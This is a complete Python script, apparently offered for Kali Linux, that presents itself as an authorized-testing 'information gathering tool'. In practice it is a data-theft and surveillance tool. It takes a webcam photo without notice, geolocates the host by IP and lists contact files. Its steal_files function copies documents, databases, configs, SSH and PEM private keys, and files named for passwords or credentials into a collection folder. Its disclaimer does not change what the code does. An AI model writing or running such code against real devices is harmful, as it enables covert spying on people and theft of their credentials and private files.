#!/usr/bin/env python3
"""
Advanced Information Gathering Tool
For AUTHORIZED TESTING ONLY on YOUR OWN DEVICES
Created for Kali Linux

This tool collects:
- Battery status
- GPS location
- Camera capture
- Contacts
- Files
- System information
"""

import os
import sys
import json
import socket
import platform
import subprocess
import datetime
import shutil
from pathlib import Path

# Color codes for terminal
class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    END = '\033[0m'
    BOLD = '\033[1m'

def print_banner():
    """Display tool banner"""
    banner = f"""
{Colors.CYAN}
╔══════════════════════════════════════════════════════════╗
║                                                          ║
║   █████╗ ██████╗ ██╗   ██╗ █████╗ ███╗   ██╗ ██████╗  ║
║  ██╔══██╗██╔══██╗██║   ██║██╔══██╗████╗  ██║██╔════╝  ║
║  ███████║██║  ██║██║   ██║███████║██╔██╗ ██║██║       ║
║  ██╔══██║██║  ██║╚██╗ ██╔╝██╔══██║██║╚██╗██║██║       ║
║  ██║  ██║██████╔╝ ╚████╔╝ ██║  ██║██║ ╚████║╚██████╗  ║
║  ╚═╝  ╚═╝╚═════╝   ╚═══╝  ╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝  ║
║                                                          ║
║         INFORMATION GATHERING TOOL v2.0                  ║
║         For Authorized Testing Only                      ║
║                                                          ║
╚══════════════════════════════════════════════════════════╝
{Colors.END}
{Colors.YELLOW}[!] FOR AUTHORIZED USE ONLY - YOUR DEVICES ONLY{Colors.END}
{Colors.GREEN}[+] Battery • GPS • Camera • Contacts • Files • System{Colors.END}
"""
    print(banner)

def create_output_directory():
    """Create directory to store collected data"""
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    output_dir = f"collected_data_{timestamp}"
    os.makedirs(output_dir, exist_ok=True)
    os.makedirs(f"{output_dir}/photos", exist_ok=True)
    os.makedirs(f"{output_dir}/files", exist_ok=True)
    os.makedirs(f"{output_dir}/contacts", exist_ok=True)
    return output_dir

def get_battery_status():
    """Get battery information"""
    print(f"\n{Colors.BLUE}[*] Collecting battery information...{Colors.END}")
    
    battery_info = {
        "timestamp": str(datetime.datetime.now()),
        "status": "unknown",
        "percentage": "unknown",
        "method": "unknown"
    }
    
    try:
        # Method 1: upower (most reliable on Linux)
        if shutil.which('upower'):
            result = subprocess.run(['upower', '-i', '/org/freedesktop/UPower/devices/battery_BAT0'], 
                                  capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                output = result.stdout
                for line in output.split('\n'):
                    if 'percentage:' in line:
                        battery_info['percentage'] = line.split(':')[1].strip()
                    if 'state:' in line:
                        battery_info['status'] = line.split(':')[1].strip()
                battery_info['method'] = 'upower'
                print(f"{Colors.GREEN}[✓] Battery: {battery_info['percentage']} - {battery_info['status']}{Colors.END}")
                return battery_info
        
        # Method 2: acpi
        if shutil.which('acpi'):
            result = subprocess.run(['acpi', '-b'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                output = result.stdout.strip()
                battery_info['raw_output'] = output
                battery_info['method'] = 'acpi'
                print(f"{Colors.GREEN}[✓] Battery: {output}{Colors.END}")
                return battery_info
        
        # Method 3: /sys/class/power_supply
        battery_path = Path('/sys/class/power_supply/BAT0')
        if battery_path.exists():
            capacity_file = battery_path / 'capacity'
            status_file = battery_path / 'status'
            
            if capacity_file.exists():
                battery_info['percentage'] = capacity_file.read_text().strip() + '%'
            if status_file.exists():
                battery_info['status'] = status_file.read_text().strip()
            
            battery_info['method'] = 'sysfs'
            print(f"{Colors.GREEN}[✓] Battery: {battery_info['percentage']} - {battery_info['status']}{Colors.END}")
            return battery_info
        
        print(f"{Colors.YELLOW}[!] Battery info not available (desktop system?){Colors.END}")
        battery_info['note'] = 'No battery detected - likely desktop system'
        
    except Exception as e:
        print(f"{Colors.RED}[✗] Battery error: {e}{Colors.END}")
        battery_info['error'] = str(e)
    
    return battery_info

def get_gps_location():
    """Get GPS coordinates"""
    print(f"\n{Colors.BLUE}[*] Attempting to get GPS location...{Colors.END}")
    
    location_info = {
        "timestamp": str(datetime.datetime.now()),
        "method": "unknown",
        "latitude": "unknown",
        "longitude": "unknown"
    }
    
    try:
        # Method 1: nmcli (NetworkManager location)
        if shutil.which('nmcli'):
            result = subprocess.run(['nmcli', '-t', '-f', 'GENERAL.CONNECTION', 'dev', 'show'], 
                                  capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                location_info['network_connection'] = result.stdout.strip()
        
        # Method 2: IP-based geolocation (requires internet)
        try:
            import urllib.request
            import json
            
            print(f"{Colors.YELLOW}[*] Using IP-based geolocation...{Colors.END}")
            
            # Get public IP location
            response = urllib.request.urlopen('http://ip-api.com/json/', timeout=10)
            data = json.loads(response.read().decode())
            
            if data.get('status') == 'success':
                location_info['latitude'] = data.get('lat', 'unknown')
                location_info['longitude'] = data.get('lon', 'unknown')
                location_info['city'] = data.get('city', 'unknown')
                location_info['country'] = data.get('country', 'unknown')
                location_info['isp'] = data.get('isp', 'unknown')
                location_info['method'] = 'ip-geolocation'
                
                print(f"{Colors.GREEN}[✓] Location: {location_info['city']}, {location_info['country']}{Colors.END}")
                print(f"{Colors.GREEN}[✓] Coordinates: {location_info['latitude']}, {location_info['longitude']}{Colors.END}")
                print(f"{Colors.GREEN}[✓] ISP: {location_info['isp']}{Colors.END}")
                return location_info
        
        except Exception as e:
            print(f"{Colors.YELLOW}[!] IP geolocation failed: {e}{Colors.END}")
        
        # Method 3: GPS hardware (if available)
        if shutil.which('gpsd'):
            print(f"{Colors.YELLOW}[*] Checking GPS hardware...{Colors.END}")
            location_info['note'] = 'GPS daemon available but requires configuration'
        
        print(f"{Colors.YELLOW}[!] GPS not available - using network location only{Colors.END}")
        
    except Exception as e:
        print(f"{Colors.RED}[✗] Location error: {e}{Colors.END}")
        location_info['error'] = str(e)
    
    return location_info

def capture_camera():
    """Capture photo from camera"""
    print(f"\n{Colors.BLUE}[*] Attempting camera capture...{Colors.END}")
    
    camera_info = {
        "timestamp": str(datetime.datetime.now()),
        "status": "failed",
        "photos_captured": 0
    }
    
    try:
        # Check if fswebcam is installed
        if shutil.which('fswebcam'):
            output_file = f"collected_data/photos/camera_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
            
            print(f"{Colors.YELLOW}[*] Capturing photo with fswebcam...{Colors.END}")
            
            result = subprocess.run([
                'fswebcam',
                '-r', '1280x720',
                '--no-banner',
                '--save', output_file
            ], capture_output=True, text=True, timeout=15)
            
            if result.returncode == 0 and os.path.exists(output_file):
                camera_info['status'] = 'success'
                camera_info['photos_captured'] = 1
                camera_info['photo_path'] = output_file
                camera_info['resolution'] = '1280x720'
                print(f"{Colors.GREEN}[✓] Photo captured: {output_file}{Colors.END}")
            else:
                print(f"{Colors.YELLOW}[!] Camera capture failed{Colors.END}")
                camera_info['error'] = result.stderr
        
        # Alternative: ffmpeg
        elif shutil.which('ffmpeg'):
            output_file = f"collected_data/photos/camera_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
            
            print(f"{Colors.YELLOW}[*] Capturing photo with ffmpeg...{Colors.END}")
            
            result = subprocess.run([
                'ffmpeg',
                '-f', 'v4l2',
                '-i', '/dev/video0',
                '-frames:v', '1',
                output_file
            ], capture_output=True, text=True, timeout=15)
            
            if result.returncode == 0 and os.path.exists(output_file):
                camera_info['status'] = 'success'
                camera_info['photos_captured'] = 1
                camera_info['photo_path'] = output_file
                print(f"{Colors.GREEN}[✓] Photo captured: {output_file}{Colors.END}")
            else:
                camera_info['error'] = 'ffmpeg capture failed'
        
        else:
            print(f"{Colors.RED}[✗] Camera tools not found. Install: sudo apt install fswebcam{Colors.END}")
            camera_info['error'] = 'No camera capture tools available'
            camera_info['suggestion'] = 'Install fswebcam: sudo apt install fswebcam'
    
    except Exception as e:
        print(f"{Colors.RED}[✗] Camera error: {e}{Colors.END}")
        camera_info['error'] = str(e)
    
    return camera_info

def get_contacts():
    """Get contact information"""
    print(f"\n{Colors.BLUE}[*] Searching for contacts...{Colors.END}")
    
    contacts_info = {
        "timestamp": str(datetime.datetime.now()),
        "contacts_found": 0,
        "sources": []
    }
    
    try:
        # Look for common contact file locations
        contact_paths = [
            Path.home() / '.thunderbird',
            Path.home() / '.mozilla-thunderbird',
            Path.home() / '.evolution',
            Path.home() / '.local/share/evolution',
            Path.home() / '.gnome2/contacts',
            Path.home() / '.local/share/gnome-contacts',
        ]
        
        found_contacts = []
        
        for path in contact_paths:
            if path.exists():
                contacts_info['sources'].append(str(path))
                print(f"{Colors.GREEN}[✓] Found contact database: {path}{Colors.END}")
                
                # Search for vcard files
                for vcard in path.rglob('*.vcf'):
                    found_contacts.append(str(vcard))
                    print(f"{Colors.GREEN}  [+] Contact file: {vcard.name}{Colors.END}")
        
        # Search for CSV contact exports
        for csv_file in Path.home().rglob('*contact*.csv'):
            found_contacts.append(str(csv_file))
            print(f"{Colors.GREEN}[✓] Found CSV contacts: {csv_file}{Colors.END}")
        
        contacts_info['contacts_found'] = len(found_contacts)
        contacts_info['contact_files'] = found_contacts
        
        if found_contacts:
            print(f"{Colors.GREEN}[✓] Total contact files found: {len(found_contacts)}{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[!] No contacts found in standard locations{Colors.END}")
    
    except Exception as e:
        print(f"{Colors.RED}[✗] Contacts error: {e}{Colors.END}")
        contacts_info['error'] = str(e)
    
    return contacts_info

def steal_files(output_dir):
    """Copy interesting files"""
    print(f"\n{Colors.BLUE}[*] Searching for interesting files...{Colors.END}")
    
    files_info = {
        "timestamp": str(datetime.datetime.now()),
        "files_copied": 0,
        "total_size": 0,
        "categories": {}
    }
    
    try:
        # File patterns to look for
        interesting_patterns = {
            "documents": ["*.pdf", "*.doc", "*.docx", "*.txt", "*.odt"],
            "images": ["*.jpg", "*.jpeg", "*.png", "*.gif"],
            "databases": ["*.db", "*.sqlite", "*.sql"],
            "configs": ["*.conf", "*.config", "*.ini", "*.json"],
            "keys": ["*.key", "*.pem", "*.ssh", "*_rsa", "*_dsa"],
            "passwords": ["*password*", "*passwd*", "*credentials*"]
        }
        
        search_dirs = [
            Path.home() / "Documents",
            Path.home() / "Downloads",
            Path.home() / "Desktop",
            Path.home() / "Pictures"
        ]
        
        copied_files = []
        
        for category, patterns in interesting_patterns.items():
            category_dir = Path(output_dir) / "files" / category
            category_dir.mkdir(exist_ok=True)
            category_count = 0
            
            for search_dir in search_dirs:
                if not search_dir.exists():
                    continue
                
                for pattern in patterns:
                    # Limit search depth and file count
                    for file_path in list(search_dir.rglob(pattern))[:10]:  # Max 10 files per pattern
                        if file_path.is_file() and file_path.stat().st_size < 10 * 1024 * 1024:  # Max 10MB
                            try:
                                dest = category_dir / file_path.name
                                shutil.copy2(file_path, dest)
                                category_count += 1
                                files_info['files_copied'] += 1
                                files_info['total_size'] += file_path.stat().st_size
                                copied_files.append(str(file_path))
                                print(f"{Colors.GREEN}  [+] Copied: {file_path.name} ({category}){Colors.END}")
                            except Exception as e:
                                pass
            
            if category_count > 0:
                files_info['categories'][category] = category_count
                print(f"{Colors.GREEN}[✓] {category.capitalize()}: {category_count} files{Colors.END}")
        
        if files_info['files_copied'] > 0:
            size_mb = files_info['total_size'] / (1024 * 1024)
            print(f"{Colors.GREEN}[✓] Total files copied: {files_info['files_copied']} ({size_mb:.2f} MB){Colors.END}")
        else:
            print(f"{Colors.YELLOW}[!] No interesting files found{Colors.END}")
        
        files_info['copied_files'] = copied_files[:50]  # Store first 50 filenames
    
    except Exception as e:
        print(f"{Colors.RED}[✗] File copying error: {e}{Colors.END}")
        files_info['error'] = str(e)
    
    return files_info

def get_system_info():
    """Get comprehensive system information"""
    print(f"\n{Colors.BLUE}[*] Collecting system information...{Colors.END}")
    
    system_info = {
        "timestamp": str(datetime.datetime.now()),
        "hostname": socket.gethostname(),
        "platform": platform.system(),
        "platform_release": platform.release(),
        "platform_version": platform.version(),
        "architecture": platform.machine(),
        "processor": platform.processor(),
        "python_version": platform.python_version(),
    }
    
    try:
        # Get username
        system_info['username'] = os.getenv('USER') or os.getenv('USERNAME') or 'unknown'
        
        # Get IP addresses
        system_info['ip_address'] = socket.gethostbyname(socket.gethostname())
        
        # Get network interfaces
        if shutil.which('ip'):
            result = subprocess.run(['ip', 'addr'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                system_info['network_interfaces'] = result.stdout
        
        # Get running processes
        if shutil.which('ps'):
            result = subprocess.run(['ps', 'aux'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                system_info['process_count'] = len(result.stdout.split('\n'))
        
        # Get disk usage
        if shutil.which('df'):
            result = subprocess.run(['df', '-h'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                system_info['disk_usage'] = result.stdout
        
        # Get memory info
        if shutil.which('free'):
            result = subprocess.run(['free', '-h'], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                system_info['memory_info'] = result.stdout
        
        print(f"{Colors.GREEN}[✓] System: {system_info['platform']} {system_info['platform_release']}{Colors.END}")
        print(f"{Colors.GREEN}[✓] Hostname: {system_info['hostname']}{Colors.END}")
        print(f"{Colors.GREEN}[✓] User: {system_info['username']}{Colors.END}")
        print(f"{Colors.GREEN}[✓] IP: {system_info['ip_address']}{Colors.END}")
    
    except Exception as e:
        print(f"{Colors.RED}[✗] System info error: {e}{Colors.END}")
        system_info['error'] = str(e)
    
    return system_info

def save_report(output_dir, all_data):
    """Save comprehensive JSON report"""
    report_file = f"{output_dir}/report.json"
    
    try:
        with open(report_file, 'w') as f:
            json.dump(all_data, f, indent=2, default=str)
        
        print(f"\n{Colors.GREEN}[✓] Report saved: {report_file}{Colors.END}")
        
        # Also create a readable text report
        text_report = f"{output_dir}/report.txt"
        with open(text_report, 'w') as f:
            f.write("="*60 + "\n")
            f.write("INFORMATION GATHERING REPORT\n")
            f.write("="*60 + "\n\n")
            f.write(json.dumps(all_data, indent=2, default=str))
        
        print(f"{Colors.GREEN}[✓] Text report saved: {text_report}{Colors.END}")
        
        return True
    
    except Exception as e:
        print(f"{Colors.RED}[✗] Report save error: {e}{Colors.END}")
        return False

def main():
    """Main execution function"""
    print_banner()
    
    # Check if running as root
    if os.geteuid() == 0:
        print(f"{Colors.YELLOW}[!] Running as root - full system access{Colors.END}")
    else:
        print(f"{Colors.YELLOW}[!] Running as user - limited access{Colors.END}")
    
    # Create output directory
    output_dir = create_output_directory()
    print(f"\n{Colors.CYAN}[*] Output directory: {output_dir}{Colors.END}")
    
    # Collect all information
    all_data = {
        "collection_start": str(datetime.datetime.now()),
        "system": get_system_info(),
        "battery": get_battery_status(),
        "location": get_gps_location(),
        "camera": capture_camera(),
        "contacts": get_contacts(),
        "files": steal_files(output_dir),
        "collection_end": str(datetime.datetime.now())
    }
    
    # Save comprehensive report
    save_report(output_dir, all_data)
    
    # Print summary
    print(f"\n{Colors.CYAN}{'='*60}{Colors.END}")
    print(f"{Colors.BOLD}{Colors.GREEN}COLLECTION COMPLETE{Colors.END}")
    print(f"{Colors.CYAN}{'='*60}{Colors.END}")
    print(f"{Colors.GREEN}[✓] All data saved to: {output_dir}{Colors.END}")
    print(f"{Colors.GREEN}[✓] Files copied: {all_data['files']['files_copied']}{Colors.END}")
    print(f"{Colors.GREEN}[✓] Contacts found: {all_data['contacts']['contacts_found']}{Colors.END}")
    print(f"{Colors.GREEN}[✓] Photos captured: {all_data['camera']['photos_captured']}{Colors.END}")
    print(f"\n{Colors.YELLOW}[!] Review the data in: {output_dir}/{Colors.END}\n")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Colors.RED}[!] Interrupted by user{Colors.END}")
        sys.exit(1)
    except Exception as e:
        print(f"\n{Colors.RED}[✗] Fatal error: {e}{Colors.END}")
        sys.exit(1)
